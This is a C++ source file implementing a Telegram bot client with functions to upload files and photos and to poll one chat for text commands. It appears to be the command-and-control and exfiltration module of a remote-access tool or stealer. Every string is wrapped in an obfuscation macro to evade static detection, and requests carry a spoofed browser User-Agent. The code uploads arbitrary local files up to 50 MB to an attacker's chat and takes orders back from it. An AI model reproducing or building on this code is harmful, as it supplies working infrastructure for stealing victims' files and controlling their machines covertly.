// util/telegram.cpp
#include "telegram.hpp"
#include "xstr.hpp"
#include <curl/curl.h>
#include <nlohmann/json.hpp>
#include <fstream>
#include <sstream>
#include <filesystem>
#include <thread>

using json = nlohmann::json;
namespace fs = std::filesystem;

namespace tg {

static long long last_update_id = 0;

static std::string BASE() {
    return XS("https://api.telegram.org/bot") + get_token();
}

static size_t write_cb(char* ptr, size_t size,
                        size_t nmemb, std::string* s) {
    s->append(ptr, size * nmemb);
    return size * nmemb;
}

// ── post_json avec retry ─────────────────────────────────────────────────────
static std::string post_json(const std::string& endpoint,
                              const std::string& body,
                              int retries = 3) {
    for (int attempt = 0; attempt < retries; ++attempt) {
        CURL* curl = curl_easy_init();
        if (!curl) {
            Sleep(1000);
            continue;
        }
        std::string resp;
        std::string url = BASE() + endpoint;

        struct curl_slist* headers = nullptr;
        headers = curl_slist_append(headers,
                    XS("Content-Type: application/json").c_str());

        curl_easy_setopt(curl, CURLOPT_URL,           url.c_str());
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS,    body.c_str());
        curl_easy_setopt(curl, CURLOPT_HTTPHEADER,    headers);
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_cb);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA,     &resp);
        curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER,1L);
        curl_easy_setopt(curl, CURLOPT_TIMEOUT,       30L);
        // User-Agent neutre
        curl_easy_setopt(curl, CURLOPT_USERAGENT,
                         XS("Mozilla/5.0 (Windows NT 10.0; Win64; x64)").c_str());

        CURLcode res = curl_easy_perform(curl);
        curl_slist_free_all(headers);
        curl_easy_cleanup(curl);

        if (res == CURLE_OK && !resp.empty()) return resp;

        // Backoff avant retry
        Sleep(static_cast<DWORD>(1000 * (1 << attempt)));
    }
    return "";
}

// ── send_message ─────────────────────────────────────────────────────────────
bool send_message(const std::string& text) {
    // Telegram limite les messages à 4096 chars
    if (text.empty()) return false;
    json j;
    j[XS("chat_id")]    = get_chat();
    j[XS("text")]       = text.substr(0, 4096);
    j[XS("parse_mode")] = XS("HTML");
    std::string r = post_json(XS("/sendMessage"), j.dump());
    if (r.empty()) return false;
    auto parsed = json::parse(r, nullptr, false);
    if (parsed.is_discarded()) return false;
    return parsed.value(XS("ok"), false);
}

// ── send_file ────────────────────────────────────────────────────────────────
bool send_file(const std::string& filepath,
               const std::string& caption) {
    std::error_code ec;
    if (!fs::exists(filepath, ec)) return false;

    // Telegram limite les fichiers à 50 MB via bot API
    auto size = fs::file_size(filepath, ec);
    if (ec || size > 50ULL * 1024 * 1024) return false;

    for (int attempt = 0; attempt < 3; ++attempt) {
        CURL* curl = curl_easy_init();
        if (!curl) { Sleep(1000); continue; }

        std::string resp;
        std::string url = BASE() + XS("/sendDocument");

        curl_mime* mime = curl_mime_init(curl);
        curl_mimepart* part;

        part = curl_mime_addpart(mime);
        curl_mime_name(part, XS("chat_id").c_str());
        curl_mime_data(part,
            std::to_string(get_chat()).c_str(), CURL_ZERO_TERMINATED);

        part = curl_mime_addpart(mime);
        curl_mime_name(part, XS("document").c_str());
        curl_mime_filedata(part, filepath.c_str());

        if (!caption.empty()) {
            part = curl_mime_addpart(mime);
            curl_mime_name(part, XS("caption").c_str());
            curl_mime_data(part,
                caption.substr(0, 1024).c_str(), CURL_ZERO_TERMINATED);
        }

        curl_easy_setopt(curl, CURLOPT_URL,           url.c_str());
        curl_easy_setopt(curl, CURLOPT_MIMEPOST,      mime);
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_cb);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA,     &resp);
        curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER,1L);
        curl_easy_setopt(curl, CURLOPT_TIMEOUT,       120L); // 120s pour gros fichiers
        curl_easy_setopt(curl, CURLOPT_USERAGENT,
                         XS("Mozilla/5.0 (Windows NT 10.0; Win64; x64)").c_str());

        CURLcode res = curl_easy_perform(curl);
        curl_mime_free(mime);
        curl_easy_cleanup(curl);

        if (res == CURLE_OK && !resp.empty()) {
            auto parsed = json::parse(resp, nullptr, false);
            if (!parsed.is_discarded() && parsed.value(XS("ok"), false))
                return true;
        }
        Sleep(static_cast<DWORD>(1000 * (1 << attempt)));
    }
    return false;
}

// ── send_photo ───────────────────────────────────────────────────────────────
bool send_photo(const std::string& filepath,
                const std::string& caption) {
    std::error_code ec;
    if (!fs::exists(filepath, ec)) return false;

    for (int attempt = 0; attempt < 3; ++attempt) {
        CURL* curl = curl_easy_init();
        if (!curl) { Sleep(1000); continue; }

        std::string resp;
        std::string url = BASE() + XS("/sendPhoto");

        curl_mime* mime = curl_mime_init(curl);
        curl_mimepart* part;

        part = curl_mime_addpart(mime);
        curl_mime_name(part, XS("chat_id").c_str());
        curl_mime_data(part,
            std::to_string(get_chat()).c_str(), CURL_ZERO_TERMINATED);

        part = curl_mime_addpart(mime);
        curl_mime_name(part, XS("photo").c_str());
        curl_mime_filedata(part, filepath.c_str());

        if (!caption.empty()) {
            part = curl_mime_addpart(mime);
            curl_mime_name(part, XS("caption").c_str());
            curl_mime_data(part,
                caption.substr(0, 1024).c_str(), CURL_ZERO_TERMINATED);
        }

        curl_easy_setopt(curl, CURLOPT_URL,           url.c_str());
        curl_easy_setopt(curl, CURLOPT_MIMEPOST,      mime);
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_cb);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA,     &resp);
        curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER,1L);
        curl_easy_setopt(curl, CURLOPT_TIMEOUT,       30L);
        curl_easy_setopt(curl, CURLOPT_USERAGENT,
                         XS("Mozilla/5.0 (Windows NT 10.0; Win64; x64)").c_str());

        CURLcode res = curl_easy_perform(curl);
        curl_mime_free(mime);
        curl_easy_cleanup(curl);

        if (res == CURLE_OK && !resp.empty()) {
            auto parsed = json::parse(resp, nullptr, false);
            if (!parsed.is_discarded() && parsed.value(XS("ok"), false))
                return true;
        }
        Sleep(static_cast<DWORD>(1000 * (1 << attempt)));
    }
    return false;
}

// ── poll_command ─────────────────────────────────────────────────────────────
std::string poll_command(int timeout_sec) {
    json j;
    j[XS("timeout")]         = timeout_sec;
    j[XS("allowed_updates")] = json::array({XS("message")});
    if (last_update_id > 0)
        j[XS("offset")] = last_update_id + 1;

    // Timeout curl = timeout long poll + marge
    std::string r = post_json(XS("/getUpdates"), j.dump(), 1);
    if (r.empty()) return "";

    auto parsed = json::parse(r, nullptr, false);
    if (parsed.is_discarded() ||
        !parsed.value(XS("ok"), false)) return "";

    auto& results = parsed[XS("result")];
    if (!results.is_array() || results.empty()) return "";

    // Draine tous les updates, retourne seulement le dernier
    // qui vient de notre chat_id
    std::string last_cmd;
    for (auto& upd : results) {
        if (!upd.contains(XS("update_id"))) continue;
        last_update_id = upd[XS("update_id")].get<long long>();

        if (!upd.contains(XS("message"))) continue;
        auto& msg = upd[XS("message")];
        if (!msg.contains(XS("text"))) continue;

        // Filtre strict : seulement les messages de notre chat_id
        long long from = msg[XS("chat")][XS("id")].get<long long>();
        if (from != get_chat()) continue;

        last_cmd = msg[XS("text")].get<std::string>();
    }
    return last_cmd;
}

} // namespace tg